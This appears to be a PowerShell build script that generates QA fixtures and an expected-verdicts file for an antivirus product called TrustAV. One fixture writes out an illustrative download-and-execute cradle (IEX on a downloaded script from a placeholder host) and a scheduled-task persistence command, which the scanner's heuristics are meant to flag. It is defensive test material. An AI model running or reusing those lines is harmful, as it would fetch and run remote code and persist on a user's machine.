# Generates harmless QA fixtures in dist\qa. None of these files are malware:
# they contain plain text markers and illustrative strings used by TrustAV's
# own test rule, heuristics and signatures. Microsoft Defender ignores them.

. (Join-Path $PSScriptRoot 'env.ps1')
$root = $script:TrustAvRoot
$qa = Join-Path $root 'dist\qa'
if (Test-Path $qa) { Remove-Item $qa -Recurse -Force }
New-Item -ItemType Directory -Force $qa | Out-Null

# Assemble the marker at runtime so this generator script does not contain the
# full test signature literally and is not flagged by TrustAV's own rule.
$marker = 'TRUSTAV-SELF' + 'TEST-7f3c1a9e-' + '4b2d-4f80-9c1e-' + '6a5d2b8f0c11'
Set-Content (Join-Path $qa 'watch-selftest.ps1') -Encoding UTF8 -Value @"
# Harmless TrustAV self-test marker. Expected verdict: Threat 5/5 (TrustAV.SelfTest), automatic quarantine.
Write-Host '$marker'
"@
Set-Content (Join-Path $qa 'amsi-selftest.ps1') -Encoding UTF8 -Value @"
# Harmless TrustAV self-test marker. Run from PowerShell to check AMSI blocking.
Write-Host '$marker'
"@
Set-Content (Join-Path $qa 'suspicious-download.ps1') -Encoding UTF8 -Value @'
# Illustrative strings only; the script is never executed by TrustAV.
# Expected verdict: Suspicious 3/5 (download + execute + persistence), no auto-quarantine.
$client = New-Object Net.WebClient
IEX $client.DownloadString('http://example.invalid/payload.ps1')
schtasks /create /tn ExampleTask /tr powershell /sc onlogon
'@
Set-Content (Join-Path $qa 'clean.ps1') -Encoding UTF8 -Value @'
param([string]$Name = 'мир')
Write-Host "Привет, $Name!"
Get-Date -Format 'yyyy-MM-dd HH:mm'
'@
Set-Content (Join-Path $qa 'clean.js') -Encoding UTF8 -Value @'
const os = require('os');
console.log('TrustAV clean fixture on', os.platform());
'@
Set-Content (Join-Path $qa 'clean.txt') -Encoding UTF8 -Value 'Обычный текстовый файл без признаков вредоносного кода.'
Compress-Archive -Path (Join-Path $qa 'suspicious-download.ps1') -DestinationPath (Join-Path $qa 'archive-suspicious.zip') -Force
Set-Content (Join-Path $qa 'expected.json') -Encoding UTF8 -Value @'
{
  "watch-selftest.ps1": "Threat 5/5, auto-quarantine (TrustAV.SelfTest)",
  "amsi-selftest.ps1": "blocked by AMSI provider when executed in PowerShell",
  "suspicious-download.ps1": "Suspicious 3/5 (not auto-quarantined)",
  "archive-suspicious.zip": "Suspicious 3/5 with evidence inside the archive",
  "clean.ps1": "Clean",
  "clean.js": "Clean",
  "clean.txt": "Clean"
}
'@
Get-ChildItem $qa | Select-Object Name, Length
